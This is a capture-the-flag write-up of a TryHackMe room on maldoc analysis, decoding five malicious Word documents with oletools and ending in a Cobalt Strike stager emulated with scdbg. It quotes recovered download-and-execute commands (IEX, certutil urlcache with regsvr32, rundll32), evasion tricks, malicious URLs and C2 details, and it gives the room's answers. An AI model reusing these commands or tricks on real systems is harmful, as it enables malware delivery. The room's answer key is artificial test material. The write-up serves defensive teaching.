---
title: "TryHackMe Squid Game: Five Maldocs, One Cobalt Strike Stager"
date: 2026-12-12T16:11:00+05:30
lastmod: 2026-12-12T16:11:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-squidgame/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - Malware Analysis
  - Static Analysis
  - Maldoc
  - oletools
  - VBA Macros
  - PowerShell
  - Cobalt Strike
  - Phishing
  - Blue Team

draft: false
description: "TryHackMe Squid Game walkthrough: five maldocs unpacked with oletools, XOR and Base64 decoding, ending in a Cobalt Strike stager emulated with scdbg."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|Squid Game |![Squid Game room icon](https://cdn-images.tryhackme.com/room-icons/08284eeb72ad634c1678330ade91edc7.png)|

## Squid Game

A standalone Hard room, not part of any module, and deliberately light on hints: five malicious Word documents, 41 questions, and a lab machine with the usual maldoc toolbox on it. If [MalDoc Static Analysis](/post/thm-room-maldoc/) was the guided tour and [Script Static Analysis](/post/thm-room-scriptstaticanalysis/) was the deobfuscation drill, this is the exam. Each "attacker" hides the payload somewhere different, and none of them puts it in the macro source where `olevba` would simply print it.

The lab opens in split view as a desktop with a terminal. I pasted an SSH public key into that terminal once and worked the rest from a normal shell, which gives copyable output and makes the screenshots below real terminal captures from the lab machine. Everything runs on the lab box: `oledump.py`, `olevba`, `olemeta`, `oletimes`, `scdbg` and `1768.py` are all installed, and the samples sit in `~/Desktop/maldocs`.

Task 1 is the invitation. The answer is **Yes**.

## Task 2: Attacker 1, a payload hiding in a shape's alt text

Start with the stream listing and the document metadata, because four of the eleven questions are answered before any macro is read:

```bash
oledump.py attacker1.doc
olemeta attacker1.doc | grep -E "subject|author|last_saved_time"
oletimes attacker1.doc | grep Root
```

![oledump stream listing for attacker1.doc with olemeta subject and author fields and the oletimes root timestamp](/img/thm-squidgame/01-a1-streams.png)

Only one stream carries the `M` flag: stream **8**, named **ThisDocument**. The author field is not a name at all, it is the phone number **213-446-1757**. The subject is **West Virginia Samanta** (the raw value has two spaces between the words, and the question asks you to remove the extra one).

The last saved time is the first format trap. `olemeta` reports `23:45:00` and `oletimes` reports `23:45:30` on the root entry. The hint says to use `oletimes`, and the accepted answer is **2019-02-07 23:45:30**.

`olevba` flags `AutoOpen` under the type **AutoExec**, then prints a wall of junk assignments. Filter out the noise and one line matters:

```vbnet
Set pNHbvwXpnbZvS = Shapes(Trim("h9mkae7"))
VBA.Shell# "CmD /C " + ... + Trim(Replace(pNHbvwXpnbZvS.AlternativeText + "", "[", "A")) + ...
```

The macro contains no payload. It reads the alternative text of a drawing shape, swaps every `[` for `A`, and hands the result to `cmd`. Alt text lives in the document body as UTF-16, so I pulled the longest UTF-16 string out of the file, applied the same replacement, and Base64-decoded it:

```python
import re, base64
d = open("attacker1.doc", "rb").read()
alt = max(re.findall(rb"(?:[\x20-\x7e]\x00){200,}", d), key=len).decode("utf-16le")
b64 = alt.split("-encodedcommand ")[1].strip().replace("[", "A")
print(base64.b64decode(b64 + "=" * (-len(b64) % 4)).decode("utf-16le"))
```

![Decoded PowerShell from attacker1.doc showing the two download URLs, the QdZGP.exe drop path and the CLSID](/img/thm-squidgame/02-a1-powershell.png)

The `[` for `A` swap is cheap and effective: a Base64 scanner looking for long runs of the Base64 alphabet sees a string full of brackets and moves on.

The decoded script answers the rest:

- The executable download comes from **fpetraardella.band/xap_102b-AZ1/704e.php?l=litten4.gas**.
- It is written to disk as **QdZGP.exe**.
- `GetFolderPath("CommonApplicationData")` resolves to **%ProgramData%**. The question wants the environment-variable form, not the .NET enum name.
- A second stage is pulled with `DownloadString` and run through `IEX` from **176.32.35.16/704e.php**.
- CLSID `C08AFD90-F2A1-11D1-8455-00A0C91F3880` is the **ShellBrowserWindow** COM object. Launching the binary through `ShellExecute` on that object makes `explorer.exe` the parent process instead of PowerShell, which breaks the Word to PowerShell to payload process chain that most detections key on.

## Task 3: Attacker 2, VBScript stored in a UserForm

`oledump.py -i` adds the compiled and source sizes per macro stream:

```bash
oledump.py -i attacker2.doc | grep " M "
  #  12: M    6655   4978+1677 'Macros/VBA/Form'
  #  13: M   15671  13867+1804 'Macros/VBA/Module1'
  #  14: M    1593    1396+197 'Macros/VBA/ThisDocument'
  #  16: M    2724    2397+327 'Macros/VBA/bxh'
```

Macros live in streams **12, 13, 14, 16**. The second of them has **13867** bytes of compiled code (the first number in the `compiled+source` pair). The largest stream in the whole document is `Data` at **63641** bytes.

The `bxh` module is short and readable once you know every string is reversed:

![oledump macro stream sizes for attacker2.doc and the bxh module with StrReverse strings](/img/thm-squidgame/03-a2-macros.png)

It writes the caption of a form control to `C:\ProgramData\pin.vbs`, then runs it. Reversing the string in the `fun` line gives **cmd /k cscript.exe C:\ProgramData\pin.vbs**.

So the real script is form data, not macro code. UserForm contents are stored in the `o` stream of the form's storage, and `oledump.py -s 9 -S` prints it as strings:

![Strings from the Macros/Form/o stream of attacker2.doc showing five DLL download URLs, the 15 second sleep and the rundll32 commands](/img/thm-squidgame/04-a2-form-o.png)

That stream, **Macros/Form/o**, holds a VBScript that builds five PowerShell `DownloadFile` one-liners from split strings (`'(New-Ob'`, `'ject Ne'`, `'t.WebCli'` and so on) and an `IEX` alias assembled from `'JOOEX'.replace('JOO','I')`.

- First domain: **priyacareers.com/u9hDQN9Yy7g/pt.html**
- Second domain: **perfectdemos.com/Gv1iNAuMKZ/pt.html**
- First DLL: **www1.dll**, and **5** DLLs in total
- Drop path: **C:\ProgramData**
- `WScript.Sleep(15000)` waits **15** seconds for the downloads to land
- Each DLL is then run with **rundll32.exe** through the `ldr` export

`olevba` also raises a VBA stomping warning on this file. It did not matter here, because the payload was never in the VBA source to begin with.

{{< ad >}}

## Task 4: Attacker 3, certutil under another name

This one is an OpenXML file, so `oledump.py` labels the streams of the embedded `vbaProject.bin` as `A1` to `A11`. The macro is tiny:

```vbnet
Sub autoopen()
LG = h("12%2%11%79%64%12%79%77%28%10%27%79%26%82%26%29%3%73%73%12%14%3%3%79%44%85%51 ...")
Dim XN As New WshShell
Call XN.run("cmd /c set u=tutil&&call copy C:\Windows\System32\cer%u%.exe C:\ProgramData\1.exe", 0)
Call XN.run(LG, 0)
End Sub
```

Two tricks. The first `run` copies `certutil.exe` to `C:\ProgramData\1.exe`, and it never writes the word "certutil": the name is assembled from `cer` plus the variable `u=tutil`. The second `run` executes a string decoded by `h()`, which splits on `%` and XORs each number with 111.

![The autoopen macro and XOR 111 decode function from attacker3.doc, followed by the decoded certutil urlcache command](/img/thm-squidgame/05-a3-xor.png)

Decoded, with the caret escapes removed:

```text
cmd /c "set u=url&&call C:\ProgramData\1.exe /urlcache /f http://8cfayv.com/bolb/jaent.php?l=liut6.cab C:\ProgramData\1.tmp && call regsvr32 C:\ProgramData\1.tmp"
```

The renamed certutil downloads a payload to `1.tmp` and `regsvr32` registers it, which runs it.

The first two answers cost me a retry each, and they are the one place in the room where I disagree with the grader. Read literally, the file being downloaded is `1.tmp` and the program that runs it is `regsvr32`. Both were rejected. The room wants **1.exe** for the executable and **certutil** for the program, which describes the renamed LOLBin rather than the payload it fetches. Both readings fit the answer masks, so the mask does not help you choose.

The rest are unambiguous:

- Download URI: **8cfayv.com/bolb/jaent.php?l=liut6.cab**
- Drop folder: **ProgramData**
- The stream that runs it all is **A3**, the `VBA/T` module holding `autoopen`

## Task 5: Attacker 4, hex strings under a repeating XOR key

`olevba` output for this sample is several hundred lines of dead branches (`If 128918 = 128918 + 1 Then End`, message boxes that can never fire, `GoTo` labels eighty characters long). Stripping lines that match those patterns leaves about forty real ones, and every string in them looks like this:

```vbnet
Set VPBCRFOQENN = CreateObject(XORI(Hextostring("3F34193F254049193F253A331522"), Hextostring("7267417269")))
```

`Hextostring` is exactly what it says, and `XORI` is a repeating-key XOR. The question hint says to "unXOR" manually with the key you found. Each call carries its own key as the second argument, so a regex over the macro decodes all of them at once:

```python
import re, subprocess
vba = subprocess.run(["olevba", "-c", "attacker4.doc"], capture_output=True, text=True).stdout
for data, key in re.findall(r'XORI\(Hextostring\("([0-9A-F]+)"\), Hextostring\("([0-9A-F]+)"\)\)', vba):
    d, k = bytes.fromhex(data), bytes.fromhex(key)
    print(f"key={k.decode():8} ->", "".join(chr(b ^ k[i % len(k)]) for i, b in enumerate(d)))
```

![Every XOR-encoded string from attacker4.doc decoded with its key, including MSXML2.XMLHTTP and the gv-roth.de URL](/img/thm-squidgame/06-a4-xor.png)

- First decoded string: **MSXML2.XMLHTTP**
- Dropped binary: **DYIATHUQLCW.exe**
- Drop folder: **TEMP** (read from `Environ("TEMP")`)
- Second binary: **bin.exe**
- Its source: **gv-roth.de/js/bin.exe**

The downloader fetches `bin.exe`, saves it as `%TEMP%\DYIATHUQLCW.exe` and opens it through `Shell.Application`. Note the different key on every string. A single-key XOR brute force over the whole file finds nothing, which is the point.

## Task 6: Attacker 5, Cobalt Strike in a control tip

The macro is one line and hides nothing about its intent:

```vbnet
Sub AutoOpen()
    Shell "powershell -nop -w hidden -encodedcommand " & CatchMeIfYouCan.SquidGame.ControlTipText
End Sub
```

The payload is the tooltip text of a checkbox on a UserForm. The form's `VBFrame` stream gives its caption, **CobaltStrikeIsEverywhere**, and the `f` stream holds the control properties, tooltip included. From there it is three layers:

1. Base64 (UTF-16) gives a PowerShell loader that Base64-decodes and gunzips a second script.
2. The second script is the stock Cobalt Strike PowerShell template: `func_get_proc_address`, `func_get_delegate_type`, a Base64 `$var_code` blob, and a loop that XORs every byte with **35**.
3. XOR 35 over the blob leaves 798 bytes of shellcode.

`strings` on the shellcode already shows the IP and the user agent, but the question hint says to use the emulator, and `scdbg` gives every remaining answer in call order:

```bash
wine /opt/scdbg/scdbg.exe /f a5_sc.bin /s -1
```

![Form caption, the three decode layers and the scdbg API trace for the attacker5.doc Cobalt Strike shellcode](/img/thm-squidgame/07-a5-scdbg.png)

- C2 server: **176.103.56.89**
- Port: **8080**
- Path: **/SjMR**
- User agent: **Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 5.1; Trident/4.0; .NET CLR 2.0.50727)**
- First two APIs: **LoadLibraryA, InternetOpenA**

`1768.py` agrees on all of it and adds that the shellcode carries license-id 1. This is an HTTP stager: it only fetches the real beacon from `/SjMR`, so the beacon configuration is not in the document at all.

## The honest bits

- Two answers in Task 4 were rejected on the first attempt, as described above. Everything else went in first time, after checking each answer against the length and punctuation of its mask.
- The `scdbg` command on the lab machine is a wrapper around the GUI launcher. Over SSH it sits there forever with no output. Calling `scdbg.exe` under `wine` directly, with `DISPLAY` pointed at the lab desktop, prints the trace and needs a `timeout` because the emulated shellcode ends in a read loop.
- `olemeta` and `oletimes` disagree by 30 seconds on Attacker 1's save time. The room grades the `oletimes` value.
- I did not open any sample in Word or detonate anything. All 41 answers come from static extraction plus shellcode emulation.

## Two things worth keeping

**The macro is the loader, the document is the payload.** Four of the five samples keep the malicious content outside the VBA source: shape alt text, a UserForm caption stream, a control tooltip. A workflow that stops at `olevba` output sees a harmless-looking `Shell` call and no indicators. When a macro references `Shapes(...)`, `.Caption`, `.ControlTipText` or `.Tag`, go and dump the object it points at.

**Do not eyeball deobfuscation, re-implement it.** Every decode routine here was under ten lines of VBA: replace one character, XOR with 111, XOR with a per-string key, XOR with 35. Porting each to a few lines of Python took minutes and decoded every string in one pass, including the ones no question asked about. That is also how you find the second-stage URL in Attacker 1 that the keyword table never listed.

Room solved 100%: 6 tasks, 41 answers.
